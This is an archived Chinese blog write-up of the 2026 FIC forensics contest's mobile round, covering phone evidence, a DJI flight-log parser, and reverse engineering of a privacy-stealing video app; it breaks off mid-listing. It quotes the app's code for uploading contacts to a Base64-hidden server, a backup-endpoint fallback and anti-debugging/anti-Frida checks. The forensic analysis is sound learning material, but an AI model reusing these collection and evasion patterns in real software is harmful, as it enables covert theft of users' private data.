---
title: 【比赛】2026-fic初赛
author: luoyinhui
blog_name: 落殷回的博客
blog_url: https://luoyinhui.github.io/
source_url: https://luoyinhui.github.io/posts/1054f165
published_at: '2026-04-23'
archived_at: '2027-01-01'
category: 08-mobile-security
tags:
- y2026
- 取证
- 完结
summary: 案情 解压密码： FIC-{e404d6e66586e9460c23755afab5a872bcf78ab4} 题目 手机 1. 分析手机检材，该手机型号为 Redmi Note 7 Pro 2. 分析手机检材，李安弘手机计划前往迪拜的日期是
  3. 分析手机检材，李安弘手机中与网站搭建人员沟通所使用的 app 安装日期...
license: 版权归原作者所有
content_hash: sha256:a83d4cb06183a3a87af65c231400d44a8c9c478316235ea87750c4a6103ae6df
---

> **原文标题**：【比赛】2026-fic初赛
> **作者 / 博客**：luoyinhui（[落殷回的博客](https://luoyinhui.github.io/)）
> **原文链接**：<https://luoyinhui.github.io/posts/1054f165>
> **发布日期**：2026-04-23 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 案情

![1054f165-1.png](./images/01.webp)

解压密码：

```
FIC-{e404d6e66586e9460c23755afab5a872bcf78ab4}
```

![1054f165-104.png](./images/02.webp)

# 题目

## 手机

### 1. 分析手机检材，该手机型号为

![1054f165-2.png](./images/03.webp)

```
Redmi Note 7 Pro
```

### 2. 分析手机检材，李安弘手机计划前往迪拜的日期是

![1054f165-3.png](./images/04.webp)

![1054f165-4.png](./images/05.webp)

### 3. 分析手机检材，李安弘手机中与网站搭建人员沟通所使用的 app 安装日期为

![1054f165-5.png](./images/06.webp)

- 所以就是 uUUTalk

![1054f165-6.png](./images/07.webp)

![1054f165-7.png](./images/08.webp)

```
20260414
```

### 4. 分析手机检材，李安弘手机中与网站搭建人员沟通所使用的 app，存放聊天数据的数据库为

```
wk_9628874a3c6b403593766496fa985893.db
```

### 5. 分析手机检材，存放聊天数据的数据库的解密密码为

```
9628874a3c6b403593766496fa985893
```

### 6. 分析手机检材，李安弘购买云服务器商家的收款备用钱包地址为

![1054f165-8.png](./images/09.webp)

```
TN8vQzB3n7W5wVca9W4kL2wP7xY9zM5nU1
```

### 7. 分析手机检材，李安弘手机中给网站搭建人员第一次转账的交易 hash 前6位为

![1054f165-9.png](./images/10.webp)

![1054f165-10.png](./images/11.webp)

![1054f165-11.png](./images/12.webp)

```
{
    "height": 0,
    "isOriginalImage": false,
    "localPath": "/storage/emulated/0/Android/data/com.talk.uuuim/cache/luban_disk_cache/9054354934843.png",
    "size": 199699,
    "type": 2,
    "url": "",
    "width": 0
}
```

![1054f165-12.png](./images/13.webp)

```
26226f
```

add:

- 同目录有三张转账图片：但最后一张没有在数据库中出现过

![1054f165-13.png](./images/14.webp)

![1054f165-14.png](./images/15.webp)

### 8. 分析手机检材，手机中使用的 AI 软件李安弘主动向 AI 提问了几次

![1054f165-15.png](./images/16.webp)

![1054f165-16.png](./images/17.webp)

- 其中5次是提问

```
5
```

### 9. 分析手机检材，李安弘手机使用的 AI 软件调用本地 AI 模型及版本为

![1054f165-17.png](./images/18.webp)

```
Qwen3.5
```

### 10. 分析手机检材，李安弘曾使用无人机航拍,分析其飞行轨迹，其在哪个县进行飞行

- 以前没遇到过，总结一下做法：发 文件在 FlightRecord 下：

![1054f165-18.png](./images/19.webp)

![1054f165-19.png](./images/20.webp)

> 下载发现本体是 DJI 的二进制飞行日志，所以我们其实可以直接用DJIrecord来一键解密这个飞行日志
> 具体步骤可以看下边这个博客
> [获取大疆无人机的飞控记录数据并绘制曲线_大疆mini能否记录飞行速度曲线-CSDN博客](https://blog.csdn.net/HUASHUDEYANJING/article/details/131837800)
> 引用自：[https://mei-you-qian.github.io/2026/05/07/2026FIC初赛/#二、手机取证](https://mei-you-qian.github.io/2026/05/07/2026FIC%E5%88%9D%E8%B5%9B/#%E4%BA%8C%E3%80%81%E6%89%8B%E6%9C%BA%E5%8F%96%E8%AF%81)

- 存档佬的脚本，[来源](https://www.cnblogs.com/lyydbk/p/20042661#_label1)：
- 依赖目录安装：`npm install dji-log-parser-js` 后使用

```python
import struct
import os
import json
import subprocess
import sys
import math
from datetime import datetime, timezone, timedelta

BASE = os.path.dirname(os.path.abspath(__file__))
NODE_PARSER = os.path.join(BASE, "parse_dji.mjs")

def call_node_parser(filepath):
    js_code = f'''
import {{ DJILog }} from "dji-log-parser-js";
import fs from "fs";

const buffer = fs.readFileSync("{filepath.replace(chr(92), "/")}");
const bytes = new Uint8Array(buffer);
try {{
    const parser = new DJILog(bytes);
    const result = {{
        version: parser.version,
        details: parser.details,
        keychainsRequest: parser.keychainsRequest ? parser.keychainsRequest() : null
    }};
    console.log(JSON.stringify(result));
}} catch (e) {{
    console.error(JSON.stringify({{error: e.message}}));
    process.exit(1);
}}
'''
    tmp_js = os.path.join(BASE, "_tmp_parse.mjs")
    with open(tmp_js, "w", encoding="utf-8") as f:
        f.write(js_code)
    try:
        result = subprocess.run(
            ["node", tmp_js],
            capture_output=True, text=True, timeout=30,
            cwd=BASE
        )
        if result.returncode != 0:
            return {"error": result.stderr.strip()}
        return json.loads(result.stdout.strip())
    finally:
        if os.path.exists(tmp_js):
            os.remove(tmp_js)

def analyze_entropy(data):
    if len(data) == 0:
        return 0.0
    freq = [0] * 256
    for b in data:
        freq[b] += 1
    total = len(data)
    entropy = -sum((c / total) * math.log2(c / total) for c in freq if c > 0)
    return entropy

def format_duration(seconds):
    m, s = divmod(int(seconds), 60)
    h, m = divmod(m, 60)
    if h > 0:
        return f"{h}小时{m}分{s}秒"
    return f"{m}分{s}秒"

def format_speed(ms):
    return f"{ms:.1f} m/s ({ms * 3.6:.1f} km/h)"

def main():
    files = sorted([
        f for f in os.listdir(BASE)
        if f.startswith("FlightRecord") and f.endswith(".txt")
    ])

    print("=" * 80)
    print("          DJI 无人机飞行记录日志分析报告")
    print("=" * 80)
    print(f"分析时间: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print(f"文件目录: {BASE}")
    print(f"日志文件数: {len(files)}")
    print()

    flights = []
    for fname in files:
        fpath = os.path.join(BASE, fname)
        fsize = os.path.getsize(fpath)

        with open(fpath, "rb") as f:
            body = f.read()

        header_val, detail_bytes, version = struct.unpack_from("<Qhb", body, 0)

        entropy = analyze_entropy(body[100:])

        parsed = call_node_parser(fpath)
        details = parsed.get("details", {})

        flights.append({
            "file": fname,
            "size": fsize,
            "version": version,
            "header_val": header_val,
            "detail_bytes": detail_bytes,
            "entropy": entropy,
            "details": details,
            "error": parsed.get("error"),
        })

    cns = timezone(timedelta(hours=8))

    for i, fl in enumerate(flights, 1):
        d = fl["details"]
        print("=" * 80)
        print(f"  飞行记录 #{i}")
        print("=" * 80)

        if fl["error"]:
            print(f"  [错误] 解析失败: {fl['error']}")
            print()
            continue

        print(f"\n  [文件信息]")
        print(f"    文件名:       {fl['file']}")
        print(f"    文件大小:     {fl['size']:,} bytes ({fl['size']/1024:.1f} KB)")
        print(f"    日志版本:     {fl['version']}")
        print(f"    数据熵值:     {fl['entropy']:.4f} bits/byte")
        print(f"    记录行数:     {d.get('recordLineCount', 'N/A')}")

        print(f"\n  [无人机信息]")
        print(f"    机型:         {d.get('aircraftName', 'N/A')}")
        print(f"    产品类型:     {d.get('productType', 'N/A')}")
        print(f"    飞行器SN:     {d.get('aircraftSn', 'N/A')}")
        print(f"    相机SN:       {d.get('cameraSn', 'N/A')}")
        print(f"    遥控器SN:     {d.get('rcSn', 'N/A')}")
        print(f"    电池SN:       {d.get('batterySn', 'N/A')}")
        print(f"    应用平台:     {d.get('appPlatform', 'N/A')}")
        print(f"    应用版本:     {d.get('appVersion', 'N/A')}")

        print(f"\n  [飞行参数]")
        start_utc = d.get("startTime", "")
        if start_utc:
            try:
                dt_utc = datetime.fromisoformat(start_utc.replace("Z", "+00:00"))
                dt_local = dt_utc.astimezone(cns)
                start_str = dt_local.strftime("%Y-%m-%d %H:%M:%S")
            except:
                start_str = start_utc
        else:
            start_str = "N/A"
        print(f"    起飞时间:     {start_str}")

        total_time = d.get("totalTime", 0)
        print(f"    飞行时长:     {format_duration(total_time)} ({total_time:.1f}s)")

        total_dist = d.get("totalDistance", 0)
        print(f"    飞行距离:     {total_dist:.3f} km ({total_dist * 1000:.1f} m)")

        max_h = d.get("maxHeight", 0)
        print(f"    最大高度:     {max_h} m")

        max_hs = d.get("maxHorizontalSpeed", 0)
        print(f"    最大水平速度: {format_speed(max_hs)}")

        max_vs = d.get("maxVerticalSpeed", 0)
        print(f"    最大垂直速度: {format_speed(max_vs)}")

        lon = d.get("longitude", 0)
        lat = d.get("latitude", 0)
        print(f"    起飞经度:     {lon:.10f}")
        print(f"    起飞纬度:     {lat:.10f}")
        if lon and lat:
            print(f"    Google地图:   https://maps.google.com/?q={lat},{lon}")

        takeoff_alt = d.get("takeOffAltitude", 0)
        print(f"    起飞点海拔:   {takeoff_alt:.1f} m")

        print(f"\n  [拍摄记录]")
        print(f"    拍照数量:     {d.get('captureNum', 0)}")
        video_time_ms = d.get("videoTime", 0)
        print(f"    录像时长:     {video_time_ms / 1000:.1f}s ({format_duration(video_time_ms / 1000)})")

        print()

    if len(flights) >= 2:
        print("=" * 80)
        print("          两次飞行对比分析")
        print("=" * 80)

        d1, d2 = flights[0]["details"], flights[1]["details"]

        print(f"\n  [基本信息对比]")
        print(f"    {'项目':<16} {'飞行#1':<30} {'飞行#2':<30}")
        print(f"    {'-'*16} {'-'*30} {'-'*30}")

        items = [
            ("起飞时间",
             lambda d: _fmt_time(d.get("startTime", ""), cns),
             lambda d: _fmt_time(d.get("startTime", ""), cns)),
            ("飞行时长",
             lambda d: format_duration(d.get("totalTime", 0)),
             lambda d: format_duration(d.get("totalTime", 0))),
            ("飞行距离",
             lambda d: f"{d.get('totalDistance', 0):.3f} km",
             lambda d: f"{d.get('totalDistance', 0):.3f} km"),
            ("最大高度",
             lambda d: f"{d.get('maxHeight', 0)} m",
             lambda d: f"{d.get('maxHeight', 0)} m"),
            ("最大水平速度",
             lambda d: format_speed(d.get("maxHorizontalSpeed", 0)),
             lambda d: format_speed(d.get("maxHorizontalSpeed", 0))),
            ("最大垂直速度",
             lambda d: format_speed(d.get("maxVerticalSpeed", 0)),
             lambda d: format_speed(d.get("maxVerticalSpeed", 0))),
            ("起飞海拔",
             lambda d: f"{d.get('takeOffAltitude', 0):.1f} m",
             lambda d: f"{d.get('takeOffAltitude', 0):.1f} m"),
            ("录像时长",
             lambda d: f"{d.get('videoTime', 0)/1000:.1f}s",
             lambda d: f"{d.get('videoTime', 0)/1000:.1f}s"),
            ("记录行数",
             lambda d: str(d.get("recordLineCount", "N/A")),
             lambda d: str(d.get("recordLineCount", "N/A"))),
            ("电池SN",
             lambda d: d.get("batterySn", "N/A"),
             lambda d: d.get("batterySn", "N/A")),
        ]

        for label, fn1, fn2 in items:
            print(f"    {label:<16} {fn1(d1):<30} {fn2(d2):<30}")

        print(f"\n  [关键发现]")
        same_aircraft = d1.get("aircraftSn") == d2.get("aircraftSn")
        same_battery = d1.get("batterySn") == d2.get("batterySn")
        same_rc = d1.get("rcSn") == d2.get("rcSn")

        print(f"    * 两次飞行使用{'同一架' if same_aircraft else '不同'}飞行器 (SN: {d1.get('aircraftSn', 'N/A')})")
        print(f"    * 两次飞行使用{'同一块' if same_battery else '不同'}电池")
        if not same_battery:
            print(f"      - 飞行#1电池: {d1.get('batterySn', 'N/A')}")
            print(f"      - 飞行#2电池: {d2.get('batterySn', 'N/A')}")
        print(f"    * 两次飞行使用{'同一个' if same_rc else '不同'}遥控器 (SN: {d1.get('rcSn', 'N/A')})")

        t1 = d1.get("totalTime", 0)
        t2 = d2.get("totalTime", 0)
        dist1 = d1.get("totalDistance", 0)
        dist2 = d2.get("totalDistance", 0)
        print(f"    * 飞行#1时长是飞行#2的 {t1/max(t2,0.01):.1f} 倍")
        print(f"    * 飞行#1距离是飞行#2的 {dist1/max(dist2,0.0001):.1f} 倍")
        print(f"    * 飞行#1最高飞行 {d1.get('maxHeight',0)}m，飞行#2仅 {d2.get('maxHeight',0)}m")

        lon1, lat1 = d1.get("longitude", 0), d1.get("latitude", 0)
        lon2, lat2 = d2.get("longitude", 0), d2.get("latitude", 0)
        if lon1 and lat1 and lon2 and lat2:
            from math import radians, cos, sin, asin, sqrt
            dlat = radians(lat2 - lat1)
            dlon = radians(lon2 - lon1)
            a = sin(dlat/2)**2 + cos(radians(lat1)) * cos(radians(lat2)) * sin(dlon/2)**2
            c = 2 * asin(sqrt(a))
            r = 6371000
            dist_m = c * r
            print(f"    * 两次起飞点相距约 {dist_m:.1f} 米")

        gap_min = 0
        try:
            dt1 = datetime.fromisoformat(d1.get("startTime", "").replace("Z", "+00:00"))
            dt2 = datetime.fromisoformat(d2.get("startTime", "").replace("Z", "+00:00"))
            gap = (dt2 - dt1).total_seconds() - t1
            if gap > 0:
                gap_min = gap / 60
                print(f"    * 两次飞行间隔约 {gap_min:.1f} 分钟 (飞行#1着陆到飞行#2起飞)")
        except:
            pass

        h1 = d1.get("maxHeight", 0)
        h2 = d2.get("maxHeight", 0)
        if h2 < 50 and h1 > h2:
            print(f"    * [!] 飞行#2最大高度仅{h2}m，远低于飞行#1的{h1}m，可能为低空短距测试飞行")

        v1 = d1.get("videoTime", 0)
        v2 = d2.get("videoTime", 0)
        if v1 > 10000 and v2 < 5000:
            print(f"    * 飞行#1录像时间较长({v1/1000:.1f}s)，飞行#2录像时间很短({v2/1000:.1f}s)")

        print(f"\n  [地理位置]")
        print(f"    根据坐标({lat1:.4f}, {lon1:.4f})判断，起飞位置位于中国山西省吕梁市附近")

        print()

    print("=" * 80)
    print("  注意: 飞行日志版本14，遥测数据已加密(AES)，需要DJI API密钥才能解密详细帧数据。")
    print("  以上信息来源于日志未加密的元数据(Detail)区域。")
    print("  如需完整遥测数据(轨迹、速度曲线等)，可使用AirData或DJI Logbook工具在线解析。")
    print("=" * 80)

def _fmt_time(ts_str, tz):
    if not ts_str:
        return "N/A"
    try:
        dt_utc = datetime.fromisoformat(ts_str.replace("Z", "+00:00"))
        dt_local = dt_utc.astimezone(tz)
        return dt_local.strftime("%Y-%m-%d %H:%M:%S")
    except:
        return ts_str

if __name__ == "__main__":
    main()
```

> [pydjirecord](https://github.com/rembish/pydjirecord) 使用 python 重写了 [dji-log-parser](https://github.com/lvauvillier/dji-log-parser), 并且支持所有日志格式版本 (1 至 14), 包括 XOR 加密(v7-12) 和 AES-256-CBC 加密 (v13-14).

- 可以使用现成软件：[DJI Logbook](https://github.com/arpanghosh8453/open-dronelog#setup-and-installation-windowsmacos) 下载使用或者在线网址<<https://app.opendronelog.com/>

![1054f165-20.png](./images/21.webp)

![1054f165-21.png](./images/22.webp)

- <https://www.bchrt.com/tools/latitude-longitude-query/> 得到结果：中国 陕西省 榆林市 米脂县 桃镇 南沟

> 如果本地需要, 可以搭建一个逆地址查询服务 [geodeparse](https://github.com/MisterChangRay/geodeparse).

```
米脂县
```

### 11. 分析手机检材，李安弘最近安装了一个视频类 APP，该 APP 声明了多个敏感权限用于收集用户隐私。请选择其中涉及用户隐私的敏感权限。

**A. READ_CONTACTS**
**B. READ_SMS**
C. RECEIVE_BOOT_COMPLETED
**D. READ_CALL_LOG**
E. SEND_SMS

![1054f165-22.png](./images/23.webp)

- 几乎不用多猜

![1054f165-23.png](./images/24.webp)

- 注意：C 有但是正常权限
- ABD

### 12. 上述 APP 启动后会加载一个色情网站。请找出该 APP 当网络不可用时 APP 加载的本地离线页面路径

- 直接 jadx 拿到的是 smali 代码

```
Java 源代码 (.java)
    ↓ 编译
Java 字节码 (.class) —— 这是 Java 虚拟机（JVM）的“汇编语言”
    ↓ 转换为（dx/d8 工具）
Dalvik 字节码 (.dex) —— 这是 Android 系统的“机器码”
    ↓ 反编译（baksmali 工具）
Smali 代码 (.smali) —— 这是 Dalvik 字节码的“汇编语言”文本表示
```

- 直接看两个跳转目标也能看出来，但咱稍微看下代码（ai）

```
const-string v5, "connectivity"        # v5 = "connectivity"（服务名称字符串）
invoke-virtual {v4, v5}, Lcom/livevideo/hotclub/MainActivity;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
                                       # 调用 this.getSystemService("connectivity")
move-result-object v5                  # 将返回值（Object 类型）存入 v5
check-cast v5, Landroid/net/ConnectivityManager;
                                       # 将 v5 强制类型转换为 ConnectivityManager
invoke-virtual {v5}, Landroid/net/ConnectivityManager;->getActiveNetworkInfo()Landroid/net/NetworkInfo;
                                       # 调用 cm.getActiveNetworkInfo()
move-result-object v5                  # 返回值（NetworkInfo 对象）存入 v5
if-eqz v5, :cond_1                     # 如果 v5 == null，跳转到 cond_1（无网络）
invoke-virtual {v5}, Landroid/net/NetworkInfo;->isConnected()Z
                                       # 调用 activeInfo.isConnected()
move-result v5                         # 返回值（boolean）存入 v5
if-eqz v5, :cond_1                     # 如果 v5 == 0（false），跳转到 cond_1（无网络）
const/4 v1, 0x1                        # v1 = 1（true，表示有网络）
goto :cond_2                           # 跳转到 cond_2（跳过无网络分支）

:cond_1                                # 无网络分支标签
const/4 v1, 0x0                        # v1 = 0（false，表示无网络）

:cond_2                                # 汇合点
goto :goto_0                           # 跳转到最终汇合标签
:catch_all                             # 异常捕获标签
move-exception v5                      # 异常对象存入 v5
const/4 v1, 0x0                        # 发生异常，v1 = 0（false，无网络）
goto :goto_0                           # 跳转到最终汇合

:goto_0                                # 所有路径汇合到这里
r0 = r1                                # r0 = r1（将网络状态结果复制到 r0）
android.webkit.WebView r5 = r4.f597t   # r5 = this.webView
if (r0 == 0) goto L96                  # 如果 r0 == 0（无网络），跳转到 L96
java.lang.String r0 = "https://www.sp-live88.com"
                                       # 有网络：r0 = 在线 URL
goto L98                               # 跳转到加载

:L96                                   # 无网络分支
java.lang.String r0 = "file:///android_asset/www/index.html"
                                       # 无网络：r0 = 本地页面路径

:L98                                   # 加载页面
r5.loadUrl(r0)                         # webView.loadUrl(最终URL)
return                                 # 方法结束
```

```
file:///android_asset/www/index.html
```

> 后续内容大量参考文章：<https://www.cnblogs.com/lyydbk/p/20042661#_label1>，感谢佬

### 13. 上述 APP 将非法收集的用户隐私数据上传至远程服务器。上传地址在代码中经过编码处理。请找出编码方式，还原出完整的上传服务器 URL

![1054f165-24.png](./images/25.webp)

![1054f165-25.png](./images/26.webp)

```
https://api.sp-live88.com/collect/userdata
```

### 14. 该 APP 在本地创建了 SQLite 数据库存储收集到的用户信息。请分析代码，写出用于存储用户信息的表名

![1054f165-26.png](./images/27.webp)

```
user_collection
```

### 15. 该 APP 的 assets 目录中存在一个加密配置文件 config.dat。请解密该文件，写出其中的 USDT 钱包地址

![1054f165-27.png](./images/28.webp)

```java
public static String s(Context context) throws NoSuchPaddingException, NoSuchAlgorithmException, IOException, InvalidKeyException {
    try {
        InputStream inputStreamOpen = context.getAssets().open("config.dat");
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        byte[] bArr = new byte[4096];
        while (true) {
            int i2 = inputStreamOpen.read(bArr);
            if (i2 == -1) {
                inputStreamOpen.close();
                byte[] byteArray = byteArrayOutputStream.toByteArray();
                byte[] bArrT = t(context.getString(context.getResources().getIdentifier("config_seed", "string", context.getPackageName())));
                Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
                cipher.init(2, new SecretKeySpec(bArrT, "AES"));
                return new String(cipher.doFinal(byteArray), "UTF-8");
            }
            byteArrayOutputStream.write(bArr, 0, i2);
        }
    } catch (Exception unused) {
        return null;
    }
}
```

![1054f165-28.png](./images/29.webp)

![1054f165-29.png](./images/30.webp)

```
<string name="config_seed">hotclub_2026_sec</string>
```

- 稍稍改编自佬的脚本：<https://www.cnblogs.com/lyydbk/p/20042661#_label1>

```python
import hashlib
import zipfile
import json
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

seed = "hotclub_2026_sec"

# MD5 派生 AES 密钥
md5_hash = hashlib.md5(seed.encode('utf-8')).hexdigest()
aes_key = md5_hash[:16].encode('utf-8')

# AES/ECB/PKCS5Padding 解密
with open(r"A:\2026AAfic\reworking\HotClub_v2.1.6 - 副本\assets\config.dat", "rb") as f:
    encrypted = f.read()

cipher = AES.new(aes_key, AES.MODE_ECB)
plaintext = unpad(cipher.decrypt(encrypted), AES.block_size, style="pkcs7")
config = json.loads(plaintext.decode('utf-8'))

print(config)
# 提取 USDT 钱包地址
for s in config.get('sponsors', []):
    if 'wallet' in s:
        print(f"USDT钱包地址: {s['wallet']}")
```

```
TXqH7sVn8bR4kL2mN9pW6xJ3cY5dF1gA
```

### 16. 该 APP 前端 JS 代码可以直接调用 Android 原生方法获取用户隐私数据。请分析暴露了哪些方法用于获取通讯录？

- 法一

![1054f165-115.png](./images/31.webp)

![1054f165-116.png](./images/32.webp)

![1054f165-118.png](./images/33.webp)

- 找到源码：

![1054f165-119.png](./images/34.webp)

- 法二：
- 摘录自<https://www.cnblogs.com/lyydbk/p/20042661#_label1>

> 1. 首先需要理解一个关键概念：Android中WebView可以通过 addJavascriptInterface 方法将Java 对象注入到 JavaScript 环境中，使得前端网页能够直接调用Android原生方法。被注入的方法必须带有 @JavascriptInterface 注解。
> 2. 所以解题的第一步是搜索 addJavascriptInterface 这个关键字，找到JS桥接的注册位置。在MainActivity的onCreate方法中，发现注册了一个名为 AppNative 的桥接对象，对应的Java类是 NativeBridge 。

- 走捷径就是直接搜注解

![1054f165-30.png](./images/35.webp)

- 老老实实看

![1054f165-31.png](./images/36.webp)

![1054f165-32.png](./images/37.webp)

```
com.livevideo.hotclub.bridge.NativeBridge r2 = new com.livevideo.hotclub.bridge.NativeBridge
r2.<init>(r4)
//从 new 关键字后面提取就是完整类名
java.lang.String r3 = "AppNative"
r5.addJavascriptInterface(r2, r3)
//第一个参数 r2 就是要找的对象，第二个参数 r3 是 JS 中的名称（"AppNative"）
```

![1054f165-33.png](./images/38.webp)

```
getContactsList()
```

### 17. 当主上传服务器不可达时，APP 会获取备用服务器地址。请分析备用服务器的完整域名和端口

- 接 [13. 上述 APP 将非法收集的用户隐私数据上传至远程服务器。上传地址在代码中经过编码处理。请找出编码方式，还原出完整的上传服务器 URL](/posts/1054f165/#13-%E4%B8%8A%E8%BF%B0-app-%E5%B0%86%E9%9D%9E%E6%B3%95%E6%94%B6%E9%9B%86%E7%9A%84%E7%94%A8%E6%88%B7%E9%9A%90%E7%A7%81%E6%95%B0%E6%8D%AE%E4%B8%8A%E4%BC%A0%E8%87%B3%E8%BF%9C%E7%A8%8B%E6%9C%8D%E5%8A%A1%E5%99%A8-%E4%B8%8A%E4%BC%A0%E5%9C%B0%E5%9D%80%E5%9C%A8%E4%BB%A3%E7%A0%81%E4%B8%AD%E7%BB%8F%E8%BF%87%E7%BC%96%E7%A0%81%E5%A4%84%E7%90%86-%E8%AF%B7%E6%89%BE%E5%87%BA%E7%BC%96%E7%A0%81%E6%96%B9%E5%BC%8F%E8%BF%98%E5%8E%9F%E5%87%BA%E5%AE%8C%E6%95%B4%E7%9A%84%E4%B8%8A%E4%BC%A0%E6%9C%8D%E5%8A%A1%E5%99%A8-url)

```java
public final void b(String str) {
    try {
        try {
            a(new String(Base64.decode("aHR0cHM6Ly9hcGkuc3AtbGl2ZTg4LmNvbS9jb2xsZWN0L3VzZXJkYXRh", 2), "UTF-8"), str);
        } catch (Exception unused) { //主上传服务器不可达时
            String backupEndpoint = getBackupEndpoint(); //getBackupEndpoint()获得备用网址
            if (backupEndpoint == null || backupEndpoint.isEmpty()) {
                return;
            }
            a(backupEndpoint.concat("/collect/userdata"), str); //拼接
        }
    } catch (Exception unused2) {
    }
```

![1054f165-34.png](./images/39.webp)

- native 标识，在 so 文件中，反编译 lib 文件夹下 so 文件，发现 JNI_OnLoad 函数

> **JNI_OnLoad 是 JNI（Java Native Interface）中最重要的入口函数**。当 Java 代码通过 `System.loadLibrary()` 加载一个动态库（`.so` 文件）时，系统会**自动调用**这个函数
> JNI 规范，所有 native 方法第一个参数都是 `JNIEnv*`

> 1. System.loadLibrary(“xxx”)
> 2. Android 系统加载 [libxxx.so](http://libxxx.so) 到内存
> 3. 查找并调用 JNI_OnLoad 函数 ← 自动执行！
> 4. JNI_OnLoad 注册 native 方法
> 5. 返回 JNI_VERSION_1_6
> 6. Java 代码可以调用 native 方法了

- 文件-加载 c 头文件（ [jni.h 精简版（导入 ida 版本）](/posts/17e1182d/#jni-h-%E7%B2%BE%E7%AE%80%E7%89%88%EF%BC%88%E5%AF%BC%E5%85%A5-ida-%E7%89%88%E6%9C%AC%EF%BC%89)）
- JNIEnv*参数按 y 调整类型-从而 ida 识别 JNI 函数调用

![1054f165-120.png](./images/40.webp)

- JNI 函数调用加载头文件前分析方法：

```c
(*(int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668))(a1, &unk_7EC);
// JNI 函数调用
// (*(_DWORD *)a1 + 668)) 四字节解引用a1+偏移量668
// (int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668)) 函数地址
// (int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668))(a1, &unk_7EC) 调用函数
```

![1054f165-35.png](./images/41.webp)

```c
jint JNI_OnLoad(JavaVM *vm, void *reserved)
{
  jint v2; // r5
  int v3; // r0
  JNIEnv *v5; // [sp+0h] [bp-18h] BYREF

  v5 = 0;
  if ( vm->functions->GetEnv(vm, (void **)&v5, 65542) )//  第1步：获取 JNIEnv
    return -1;
  v3 = (int)v5->functions->FindClass(v5, "com/livevideo/hotclub/collector/DataUploader");// 第2步：查找 Java 类
  v2 = -1;
  if ( v3 && ((int (__fastcall *)(JNIEnv *, int, char **, int))v5->functions[16].NewStringUTF)(v5, v3, off_312C, 2) > -1 )// 第3步：注册 native 方法
    return 65542;                               // JNI_VERSION_1_6：JNI（Java Native Interface）的版本号
  return v2;
}
```

```c
jint JNI_OnLoad(JavaVM *vm, void *reserved)
{
  jint v2; // r5
  int v3; // r0
  int v5; // [sp+0h] [bp-18h] BYREF

  v5 = 0; // JNIEnv 指针（JNIEnv*）
  if ( (*vm)->GetEnv(vm, (void **)&v5, 65542) ) //  第1步：获取 JNIEnv
    return -1;
  v3 = (*(int (__fastcall **)(int, const char *))(*(_DWORD *)v5 + 24))(
         v5,
         "com/livevideo/hotclub/collector/DataUploader");// 第2步：查找 Java 类
  v2 = -1;
  if ( v3 && (*(int (__fastcall **)(int, int, char **, int))(*(_DWORD *)v5 + 860))(v5, v3, off_312C, 2) > -1 )// 第3步：注册 native 方法
// JNI 函数调用

    return 65542;    // JNI_VERSION_1_6：JNI（Java Native Interface）的版本号
  return v2;
}
```

![1054f165-36.png](./images/42.webp)

- 追踪发现函数名、JNI 的类型签名（描述 Java 方法的参数类型和返回类型）、函数地址

```c
int __fastcall sub_944(int a1) // getBackupEndpoint a1=JNIEnv*
{
  int v3; // r0
  void *v4; // r5
  _BYTE v5[256]; // [sp+Ch] [bp-1B4h] BYREF
  _BYTE v6[16]; // [sp+10Ch] [bp-B4h] BYREF
  _BYTE v7[128]; // [sp+11Ch] [bp-A4h] BYREF
  _BYTE v8[8]; // [sp+19Ch] [bp-24h] BYREF

  if ( sub_A88() ) // 反调试（Anti-Debug） 和 反Frida检测 的函数
    return (*(int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668))(a1, &unk_7EC);
// JNI 函数调用
// (*(_DWORD *)a1 + 668)) 四字节解引用a1+偏移量668
// (int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668)) 函数地址
// (int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668))(a1, &unk_7EC) 调用函数
  v3 = sub_D14((int)&unk_817, 0x20u);
  if ( !v3 )
    return (*(int (__fastcall **)(int, void *))(*(_DWORD *)a1 + 668))(a1, &unk_7EC);
  v4 = (void *)v3;
  sub_E14((int)v8, 8, 8, (int)"https");
  sub_E14((int)v7, 128, 128, (int)"%s");
  sub_E14((int)v6, 16, 16, (int)"/api/v2");
  free(v4);
  sub_E14((int)v5, 256, 256, (int)"%s://%s%s");
  return (*(int (__fastcall **)(int, _BYTE *))(*(_DWORD *)a1 + 668))(a1, v5);
}
```

```c
int sub_A88()
{
//...
  v0 = fopen("/proc/self/status", "r");         // 读取 /proc/self/status，检查 TracerPid（调试器PID）
  if ( v0 )
  {
    v1 = v0;
    do
    {
      if ( !fgets((char *)s, 512, v1) )
      {
        fclose(v1);
        goto LABEL_8;
      }
    }
    while ( memcmp(s, "TracerPid:", 0xAu) );
    v2 = atoi(&s[0].sa_data[8]);
    fclose(v1);
    if ( v2 )
      return 1;
  }
LABEL_8:
  v3 = socket(2, 1, 0);
  if ( v3 < 0 )
  {
LABEL_14:
    v7 = fopen("/proc/self/maps", "r");
// /proc/self/maps 列出了进程所有内存映射的库文件路径
// 检查是否加载了 Frida 相关的 .so 文件
// gmain 是 GLib 的主循环，Frida 依赖 GLib
// linjector 是 Frida 的注入器
    if ( v7 )
    {
      v8 = v7;
      while ( fgets((char *)s, 512, v8) )
      {
        if ( strstr((const char *)s, "frida")
          || strstr((const char *)s, "gadget")
          || strstr((const char *)s, "gmain")
          || strstr((const char *)s, "linjector") )
        {
          fclose(v8);
          return 1;
        }
      }
      fclose(v8);
    }
    sub_E14((int)optval, 64, 64, (int)"/proc/self/task");
// /proc/self/task/ 目录下包含所有线程的 PID
// 每个线程的 /proc/self/task/<PID>/comm 文件存储线程名称
// Frida 会创建名为 gmain、gdbus、gum-js-loop 等线程
    v10 = opendir((const char *)optval);
    if ( v10 )
    {
      v11 = v10;
      while ( 1 )
      {
        while ( 1 )
        {
          v12 = readdir(v11);
          if ( !v12 )
          {
            v9 = 0;
            goto LABEL_39;
          }
          if ( v12->d_name[8] != 46 )
          {
